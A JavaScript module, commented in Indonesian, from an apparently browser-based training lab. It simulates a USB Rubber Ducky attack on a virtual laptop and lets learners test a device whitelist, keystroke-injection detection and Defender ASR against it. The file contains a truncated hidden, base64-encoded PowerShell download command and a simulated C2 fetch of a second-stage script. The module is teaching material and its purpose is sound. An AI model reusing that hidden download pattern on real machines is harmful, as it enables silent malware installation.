// Uji BadUSB: laptop + flashdisk (USB Rubber Ducky) dan lapis pertahanannya.
// Logika dari usb.js lama, kini mengubah state reaktif (bukan DOM langsung).
import { reactive } from "vue";
import { lab, machine, toast } from "./labStore.js";
import { VID, DOM, IP, labNow } from "./labData.js";
import { wazuhPush } from "./wazuhData.js";
import { sb, sbProc, sbDns, sbConn, sbHttp, sbThreat, sbEvent, sbDuck } from "./sandbox.js";
import { markTask } from "./tasks.js";
import { MALWARE } from "./malware.js";
import { tensiDetect } from "./tensi.js";

export const DEVS = [
  { id: "duck", name: "Flashdisk merah \"DATA GAJI 2026\"", sub: "Ditemukan di lobi kantor. Tidak ada yang tahu pemiliknya. Berisi malware.", label: "DATA GAJI 2026", body: "#c8102e", tag: "#ffe08a",
    vid: VID, hw: "HID Keyboard Device (Arduino LLC)", cls: "Keyboard", kind: "hid" },
  { id: "office", name: "Flashdisk kantor abu-abu (SanDisk)", sub: "Inventaris TI, aset SLN-USB-0117. Terdaftar di daftar perangkat. Aman.", label: "SLN-USB-0117", body: "#4a5568", tag: "#e9eef8",
    vid: "VID_0781&PID_5583", hw: "SanDisk Ultra Fit USB Device", cls: "DiskDrive", kind: "storage" }
];
const PAYLOAD = "powershell -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAOwAkAGMALgBEAG8AdwBuAGwAbwBhAGQA";

export const usb = reactive({
  plugged: null,            // { dev, state: enum|ok|blocked, typing }
  log: [],                  // log perangkat (tab Kontrol USB di Tensi)
  tl: [],                   // timeline monitor serangan
  result: null,             // { kind, title, text }
  ghost: null,              // flashdisk yang sedang diseret { dev, x, y }
  near: false,              // kursor dekat port USB
  // Kebijakan yang sedang diterapkan (draf ada di Tensi, tab Kontrol USB)
  pol: { wl: false, list: ["VID_046D&PID_C52B  # Logitech Unifying Receiver"], ksi: false, asr: false, applied: false }
});

export const idsOf = list => list.map(x => x.split("#")[0].trim().toUpperCase().replace(/\s+/g, "")).filter(Boolean);
const allowed = dev => idsOf(usb.pol.list).some(id => id === dev.vid.toUpperCase());

let runId = 0, t0 = 0, noticeSeq = 0;
const wait = ms => new Promise(r => setTimeout(r, ms));
const live = id => id === runId;
const loggedIn = () => lab.screen === "desktop";
const clock = () => { const d = labNow(), p = n => String(n).padStart(2, "0"); return p((d.getUTCHours() + 7) % 24) + ":" + p(d.getUTCMinutes()) + ":" + p(d.getUTCSeconds()); };

function ev(id, src, msg, lvl) {
  usb.log.unshift({ t: clock(), id, src, msg, lvl: lvl || "info" });
  sbEvent(id, src, msg, lvl);
  wazuhPush(id, msg, usb.plugged && usb.plugged.dev.vid);
}
function tl(msg, cls) { usb.tl.push({ s: ((Date.now() - t0) / 1000).toFixed(2), msg, cls: cls || "" }); }
function result(kind, title, text) {
  usb.result = { kind, title, text };
  if (usb.pol.applied && (title === "Serangan dicegah" || title === "Tertahan di lapis terakhir")) {
    markTask("blocked");
    lab.safe = { full: title === "Serangan dicegah", by: sb.duck.by, text };
  }
}

/** Get-PnpDevice lokal (SOC-WS01) ikut melihat perangkat yang sedang dicolok. */
export const localPnp = () => usb.plugged ? [{
  Status: usb.plugged.state === "ok" ? "OK" : "Error", Class: usb.plugged.dev.cls,
  FriendlyName: usb.plugged.dev.hw + (usb.plugged.state === "ok" ? "" : " (diblokir)"),
  InstanceId: (usb.plugged.dev.kind === "hid" ? "HID\\" : "USBSTOR\\") + usb.plugged.dev.vid + "\\8&2F11&0&0000"
}] : [];

// ---------- efek di layar VM ----------
function notify(title, text, kind) {
  if (!loggedIn()) return;
  const id = ++noticeSeq;
  lab.notices.push({ id, title, text, kind: kind || "", out: false });
  setTimeout(() => { const n = lab.notices.find(x => x.id === id); if (n) n.out = true; }, 4200);
  setTimeout(() => { lab.notices = lab.notices.filter(x => x.id !== id); }, 4700);
}
const avAlert = (kind, title, text, rows) => { lab.av = { kind, title, text, rows: rows || [] }; };
const avClear = () => { lab.av = null; };
function setTyping(on) { if (usb.plugged) usb.plugged.typing = on; }

async function type(id, set, text, stopAt) {
  for (let i = 0; i < text.length; i += 4) {
    if (!live(id)) return false;
    if (stopAt && i >= stopAt) return false;
    set(text.slice(0, i + 4)); await wait(12);
  }
  return true;
}

// ---------- alur colok / cabut ----------
export async function plug(dev) {
  if (usb.plugged) { toast("Port USB sedang dipakai. Cabut perangkat dulu."); return; }
  const id = ++runId; t0 = Date.now(); usb.tl = []; usb.result = null; avClear();
  usb.plugged = { dev, state: "enum", typing: false };
  if (dev.kind === "hid") markTask("usb");
  tl("Perangkat dicolok ke port USB laptop " + machine.name);
  if (dev.kind === "hid") sbDuck(1);
  await wait(450); if (!live(id)) return;
  tl("Windows enumerasi: " + dev.hw + " [" + dev.vid + "], kelas " + dev.cls, dev.kind === "hid" ? "warn" : "");
  if (dev.kind === "hid") { tl("Catatan: yang terlihat seperti flashdisk ternyata mendaftar sebagai KEYBOARD.", "warn"); sbDuck(2); }
  ev(6416, "Security", "A new external device was recognized by the system: " + dev.hw + " " + dev.vid);

  if (usb.pol.wl && !allowed(dev)) {
    usb.plugged.state = "blocked";
    ev(6423, "Security", "The installation of this device is forbidden by system policy: " + dev.vid, "warn");
    tl("Kebijakan Device Installation Restrictions: " + dev.vid + " tidak ada di whitelist -> driver TIDAK dipasang", "good");
    notify("Instalasi perangkat diblokir", "Perangkat ini diblokir oleh kebijakan sistem. Hubungi admin TI.", "warn");
    if (dev.kind === "hid") {
      avAlert("block", "Perangkat berbahaya diblokir", "Flashdisk ini menyamar sebagai keyboard dan tidak ada di whitelist. Perangkat tidak dipasang.",
        [["Perangkat", dev.hw], ["VID/PID", dev.vid], ["Ancaman", MALWARE.device], ["Tindakan", "Diblokir oleh kebijakan"]]);
      sbDuck(2, "Whitelist perangkat (Device Installation Restrictions)");
      sbThreat("sus", MALWARE.device + " diblokir", dev.hw + " [" + dev.vid + "] tidak ada di whitelist, driver tidak dipasang", "T1200");
      tensiDetect("blocked", dev.vid);
      result("good", "Serangan dicegah", "Rubber Ducky diblokir saat instalasi driver, sebelum sempat mengetik satu karakter pun.");
    } else { sbThreat("info", "Perangkat penyimpanan diblokir kebijakan", dev.hw + " [" + dev.vid + "]", ""); }
    if (dev.kind !== "hid") result("warn", "Flashdisk sah ikut terblokir", "Perangkat kantor ini belum ada di whitelist. Tambahkan " + dev.vid + " di Tensi (tab Kontrol USB) lalu terapkan ulang.");
    return;
  }
  usb.plugged.state = "ok";
  if (dev.kind === "storage") {
    tl("Driver USB Mass Storage dipasang, volume E: (SLN-USB-0117) siap", "good");
    notify(dev.hw, "Drive E: siap digunakan.");
    result("good", "Flashdisk kantor berfungsi", usb.pol.wl ? "Whitelist bekerja: perangkat sah tetap bisa dipakai." : "Perangkat terpasang (belum ada kebijakan whitelist).");
    return;
  }
  if (usb.pol.wl) tl("Peringatan: " + dev.vid + " ADA di whitelist, jadi diizinkan.", "bad");
  notify("Tensi menemukan ancaman", MALWARE.device + " pada " + dev.vid, "bad");
  avAlert("bad", "Tensi menemukan ancaman!", "Flashdisk merah yang baru dicolok terdaftar sebagai KEYBOARD dan mulai mengetik perintah sendiri untuk memasang malware " + MALWARE.family + ". Segera cabut perangkat ini!",
    [["Perangkat", dev.hw], ["VID/PID", dev.vid], ["Ancaman", MALWARE.device], ["Tingkat", "Berbahaya"]]);
  sbThreat("mal", MALWARE.device, "Perangkat berlabel flashdisk mendaftar sebagai KEYBOARD (" + dev.vid + ") dan mengetik perintah otomatis", "T1200");
  tensiDetect("device", dev.vid);
  return loggedIn() ? attack(id, dev) : lockedAttack(id);
}

async function attack(id, dev) {
  notify("Menyiapkan perangkat", dev.hw);
  await wait(700); if (!live(id)) return;
  tl("Payload DuckyScript mulai: GUI r (Win+R) dikirim dalam 15 ms", "bad"); setTyping(true); sbDuck(3);
  if (!loggedIn()) return;
  lab.run = { text: "" };
  const closeRun = () => { lab.run = null; };
  await wait(250); if (!live(id)) return closeRun();
  tl("STRING powershell -nop -w hidden -enc ... (" + PAYLOAD.length + " karakter, kecepatan ~1000 karakter/detik)", "bad");
  const done = await type(id, t => { if (lab.run) lab.run.text = t; }, PAYLOAD, usb.pol.ksi ? 12 : 0);
  if (!live(id)) return closeRun();
  if (!done && usb.pol.ksi) {
    setTyping(false); usb.plugged.state = "blocked";
    tl("Tensi: 12 karakter dalam 11 ms (~1090 cps) > ambang 30 cps -> keyboard baru dinonaktifkan", "good");
    ev(4101, "Tensi", "Keystroke injection terdeteksi dari " + dev.vid + " (1090 cps). Perangkat dinonaktifkan.", "warn");
    sbDuck(3, "Deteksi keystroke injection (Tensi)");
    sbThreat("sus", "Keystroke injection dihentikan Tensi", "~1090 karakter/detik dari " + dev.vid + ", keyboard dinonaktifkan sebelum ENTER", "T1200 · T1059.001");
    notify("Tensi", "Keyboard baru mengetik terlalu cepat dan telah dinonaktifkan.", "warn");
    await wait(900); closeRun();
    avAlert("block", "Ancaman dihentikan", "Keyboard palsu mengetik ~1090 karakter/detik dan telah dinonaktifkan sebelum perintah dijalankan.",
      [["Perangkat", dev.hw], ["VID/PID", dev.vid], ["Tindakan", "Perangkat dinonaktifkan"]]);
    result("good", "Serangan dicegah", "Deteksi keystroke injection memutus Ducky setelah 12 karakter. Perintah tidak pernah dijalankan."); return;
  }
  tl("ENTER", "bad"); await wait(120); closeRun(); setTyping(false); sbDuck(4);
  if (usb.pol.asr) {
    tl("Microsoft Defender ASR: proses powershell.exe dengan -EncodedCommand & jendela tersembunyi DIBLOKIR", "good");
    ev(1121, "Defender", "Attack Surface Reduction memblokir: powershell.exe -nop -w hidden -enc ...", "warn");
    sbProc("powershell.exe", "powershell -nop -w hidden -enc " + PAYLOAD, "sus", "Diblokir ASR sebelum berjalan").state = "exit";
    sbDuck(4, "Microsoft Defender ASR");
    sbThreat("sus", MALWARE.payload + " diblokir ASR", "powershell.exe -EncodedCommand dengan jendela tersembunyi dari keyboard palsu", "T1059.001 · T1027");
    tensiDetect("asr");
    notify("Tensi", "Tindakan ini diblokir oleh kebijakan organisasi Anda (ASR).", "warn");
    avAlert("block", "Skrip berbahaya diblokir (ASR)", "PowerShell tersembunyi dari keyboard palsu diblokir. Perangkat masih tercolok: cabut sekarang.",
      [["Proses", "powershell.exe -nop -w hidden -enc ..."], ["Ancaman", MALWARE.payload], ["Tindakan", "Diblokir"]]);
    result("warn", "Tertahan di lapis terakhir", "Ducky berhasil mengetik, tetapi payload dihentikan ASR. Keyboard palsu masih aktif dan bisa mencoba payload lain. Aktifkan whitelist atau deteksi keystroke untuk menghentikannya lebih awal.");
    return;
  }
  lab.flash = true; await wait(220); lab.flash = false;
  tl("powershell.exe berjalan dengan jendela tersembunyi (korban tidak melihat apa pun)", "bad");
  const ps = sbProc("powershell.exe", "powershell -nop -w hidden -enc " + PAYLOAD, "mal", "Jendela tersembunyi, -EncodedCommand, diketik oleh perangkat HID");
  sbThreat("mal", "Eksekusi PowerShell tersembunyi", "powershell.exe -nop -w hidden -enc ... (parent explorer.exe, diketik keyboard palsu)", "T1059.001 · T1027", ps.pid, ps.name);
  ev(1, "Sysmon", "Process Create: powershell.exe -nop -w hidden -enc JABjAD0ATgBl...  Parent: explorer.exe", "warn");
  await wait(400); if (!live(id)) return;
  tl("DNS " + DOM + " -> " + IP, "bad"); ev(22, "Sysmon", "DNS query: " + DOM + " -> " + IP); sbDns(DOM, [IP], "mal");
  tl("Koneksi keluar " + IP + ":443 -> kanal C2 aktif", "bad"); ev(3, "Sysmon", "Network connection: powershell.exe -> " + IP + ":443", "warn");
  ps.net += 2; ps.files += 14; ps.reg += 9;
  sbConn(ps, IP, 443, DOM, "mal"); sbHttp(ps, "GET", "https://" + DOM + "/stage2.ps1", 200, "4.1 Kb", "script", "mal");
  sbDuck(5);
  sbThreat("mal", "Koneksi ke server C2", "powershell.exe -> " + DOM + " (" + IP + ":443), mengunduh stage2.ps1", "T1071.001 · T1105", ps.pid, ps.name);
  tensiDetect("payload");
  const secs = ((Date.now() - t0) / 1000).toFixed(1);
  avAlert("bad", "Tensi: komputer terinfeksi " + MALWARE.family + "!", "Malware " + MALWARE.family + " dari flashdisk berhasil berjalan dan terhubung ke server penyerang. Buka Tensi untuk langkah deteksi dan solusinya.",
    [["Ancaman", MALWARE.payload], ["Proses", "powershell.exe (tersembunyi)"], ["Koneksi", IP + ":443 (" + DOM + ")"], ["Status", "Aktif - tidak dibersihkan"]]);
  result("bad", "Laptop terkompromi dalam " + secs + " detik", "Tanpa proteksi, flashdisk asing = keyboard yang mengetik perintah jahat lebih cepat dari manusia. Buka Tensi, tab Kontrol USB, terapkan pelindung, lalu colokkan ulang.");
}

async function lockedAttack(id) {
  tl("Layar terkunci: GUI r tidak berefek, ketikan masuk ke kolom password", "warn"); setTyping(true); sbDuck(3, "Layar terkunci (Win+L)");
  if (lab.screen === "login") await type(id, t => { lab.login.inject = t; }, PAYLOAD.slice(0, 48));
  setTyping(false); if (!live(id)) return;
  tl("ENTER -> password salah, payload gagal");
  sbThreat("sus", "Keystroke injection saat layar terkunci", "Ketikan masuk ke kolom password; payload gagal", "T1200");
  if (lab.screen === "login") lab.login.submitTick++;
  result("warn", "Gagal karena layar terkunci", "Mengunci layar (Win+L) membantu, tetapi bukan proteksi: Ducky bisa diprogram DELAY menunggu pengguna login. Login lalu uji lagi.");
}

export function unplug() {
  if (!usb.plugged) return;
  runId++;
  const dev = usb.plugged.dev;
  usb.plugged = null;
  lab.run = null; lab.flash = false;
  if (t0) tl("Perangkat dicabut");
  ev(6420, "Security", "The device was disabled/removed: " + dev.vid);
}

export function resetMonitor() { unplug(); avClear(); usb.tl = []; t0 = 0; usb.result = null; }

/** Terapkan kebijakan dari Tensi, tab Kontrol USB (gpupdate /force). */
export function applyPolicy(draft) {
  markTask("policy");
  Object.assign(usb.pol, { wl: draft.wl, ksi: draft.ksi, asr: draft.asr, applied: true, list: draft.list.split("\n").map(s => s.trim()).filter(Boolean) });
  const ids = idsOf(usb.pol.list), duckOk = ids.includes(VID.toUpperCase());
  ev(4100, "Tensi", "Kebijakan diterapkan: whitelist=" + (usb.pol.wl ? "ON (" + ids.length + " ID)" : "OFF") + ", keystroke=" + (usb.pol.ksi ? "ON" : "OFF") + ", ASR=" + (usb.pol.asr ? "ON" : "OFF"));
  if (usb.pol.wl && duckOk) toast("Peringatan: " + VID + " (Arduino) ada di whitelist!");
  else toast("Kebijakan diterapkan. Colokkan ulang perangkat untuk menguji.");
}

// ---------- seret & lepas ----------
let portEl = null;
export const setPortEl = el => { portEl = el; };
export function distToPort(x, y) {
  if (!portEl) return Infinity;
  const p = portEl.getBoundingClientRect();
  return Math.hypot(x - (p.left + p.width / 2), y - (p.top + p.height / 2));
}

/**
 * Mulai menyeret flashdisk. mode "in" = dari meja ke port, "out" = cabut dari port.
 * Klik tanpa menggeser pada flashdisk tercolok = cabut.
 */
export function startDrag(e, dev, mode) {
  if (e.button !== 0) return;
  e.preventDefault();
  const r = e.currentTarget.getBoundingClientRect(), dx = e.clientX - r.left, dy = e.clientY - r.top, sx = e.clientX, sy = e.clientY;
  let moved = mode === "in";
  if (mode === "in") usb.ghost = { dev, x: r.left, y: r.top };
  const mv = ev2 => {
    if (!moved) { if (Math.hypot(ev2.clientX - sx, ev2.clientY - sy) < 6) return; moved = true; }
    usb.ghost = { dev, x: ev2.clientX - dx, y: ev2.clientY - dy, out: mode === "out" };
    usb.near = distToPort(ev2.clientX, ev2.clientY) < 110;
  };
  const up = ev2 => {
    document.removeEventListener("pointermove", mv); document.removeEventListener("pointerup", up);
    usb.ghost = null; usb.near = false;
    const d = distToPort(ev2.clientX, ev2.clientY);
    if (mode === "in") { if (d < 110) plug(dev); }
    else if (!moved || d > 110) unplug();
  };
  document.addEventListener("pointermove", mv); document.addEventListener("pointerup", up);
}
